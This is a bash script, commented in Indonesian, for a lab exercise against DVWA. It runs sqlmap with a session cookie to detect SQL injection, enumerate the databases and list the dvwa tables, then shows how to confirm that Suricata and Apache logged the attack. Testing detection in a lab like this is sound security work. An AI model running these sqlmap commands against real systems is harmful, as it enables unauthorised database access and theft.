#!/bin/bash
# sqli_test.sh - Tahap 3: SQL Injection ke DVWA menggunakan sqlmap
# Jalankan dari Arch Linux: ./sqli_test.sh <TARGET_IP> <PHPSESSID>
# Install: sudo pacman -S sqlmap
#
# PERSIAPAN sebelum jalankan ini:
# 1. Buka http://<TARGET_IP>/DVWA/setup.php → klik "Create / Reset Database"
# 2. Login: admin / password
# 3. Menu "DVWA Security" → set ke "low" → Submit
# 4. Buka halaman "SQL Injection" di menu kiri
# 5. Buka DevTools browser (F12) → Application → Cookies → copy nilai PHPSESSID

if [ -z "$1" ] || [ -z "$2" ]; then
  echo "Penggunaan: ./sqli_test.sh <TARGET_IP> <PHPSESSID>"
  echo "Contoh   : ./sqli_test.sh 54.123.45.67 abc123def456ghij"
  echo ""
  echo "Cara dapat PHPSESSID:"
  echo "  Browser → F12 → Application → Cookies → copy nilai PHPSESSID"
  exit 1
fi

TARGET=$1
SESSION=$2
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
OUTDIR="../docs/screenshots"
mkdir -p "$OUTDIR"

BASE_URL="http://${TARGET}/DVWA/vulnerabilities/sqli"
COOKIE="PHPSESSID=${SESSION}; security=low"

echo "========================================"
echo " PHASE 3: SQL INJECTION SIMULATION"
echo " Target  : $BASE_URL"
echo " Cookie  : $COOKIE"
echo " Waktu   : $(date)"
echo "========================================"

echo ""
echo "[1/3] Test dasar - deteksi apakah ada SQL injection..."
sqlmap -u "${BASE_URL}/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  --batch \
  --level=1 \
  --risk=1 \
  2>&1 | tee "${OUTDIR}/sqli_basic_${TIMESTAMP}.txt"

echo ""
echo "[2/3] Enumerate databases (ini yang paling jelas ter-log di Suricata)..."
sqlmap -u "${BASE_URL}/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  --batch \
  --dbs \
  --level=2 \
  2>&1 | tee "${OUTDIR}/sqli_dbs_${TIMESTAMP}.txt"

echo ""
echo "[3/3] Dump tabel dari database dvwa..."
sqlmap -u "${BASE_URL}/?id=1&Submit=Submit" \
  --cookie="$COOKIE" \
  --batch \
  -D dvwa \
  --tables \
  2>&1 | tee "${OUTDIR}/sqli_tables_${TIMESTAMP}.txt"

echo ""
echo "========================================"
echo " SQL Injection test selesai."
echo " Hasil disimpan di: $OUTDIR"
echo ""
echo " Verifikasi deteksi di EC2:"
echo "   sudo tail -50 /var/log/suricata/eve.json | jq 'select(.event_type==\"alert\") | .alert.signature'"
echo "   sudo grep 'sqlmap' /var/log/apache2/access.log | tail -10"
echo "========================================"
